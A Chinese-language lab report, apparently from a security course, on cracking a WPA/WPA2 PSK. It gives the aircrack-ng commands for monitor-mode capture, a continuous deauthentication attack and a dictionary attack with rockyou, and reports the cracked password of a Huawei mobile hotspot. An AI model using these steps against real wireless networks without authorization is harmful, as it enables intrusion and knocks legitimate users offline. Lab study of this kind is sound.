# WPA/WPA2 PSK破解实验

---

## 实验目标
- 完成对 `WPA/WPA2 PSK` 密钥的破解

---

## 实验环境
- Kali-linux-2024.2
- Ralink 802.11 n WLAN [0101] 无线网卡

---

## 实验步骤
1. 在监视模式下启动⽆线⽹络抓包
    ```bash
    airmon-ng start wlan0
    airodump-ng wlan0mon --channel 11 -w saved --beacons
    ```
    ![alt text](img/抓包.png)
2. 开启⼀个新的终端，进⾏ `Deauthentication` 攻击
    ```bash
    aireplay-ng --deauth 0 -a 82:1C:6D:AA:EC:BF wlan0mon
    ```
3. 使⽤ `aircrack-ng` 完成密码破解
    ```bash
    aircrack-ng -w /usr/share/wordlists/rockyou.txt -b 82:1C:6D:AA:EC:BF saved-01.cap
    ```
    ![alt text](img/成功找到密码.png)
    在确保正确抓到了4次握手消息，并拿到了`SSID`, `AP MAC` 和 `STA MAC`等关键参数后，使用字典爆破攻击成功拿到了 `WPA/WPA2 PSK` 秘钥
3. `HUAWEI MOBILE WIFI` 的密码为12345678

---

## 遇到的问题及解决办法
- 执行
    ```bash
    aircrack-ng -w /usr/share/wordlists/rockyou.txt -b 82:1C:6D:AA:EC:BF saved-01.cap
    ```
    时遇到问题，首先检查发现`/usr/share/wordlists`目录下存在`rockyou.txt.gz`文件，那么将gz文件解压出来后，重新执行命令即可。
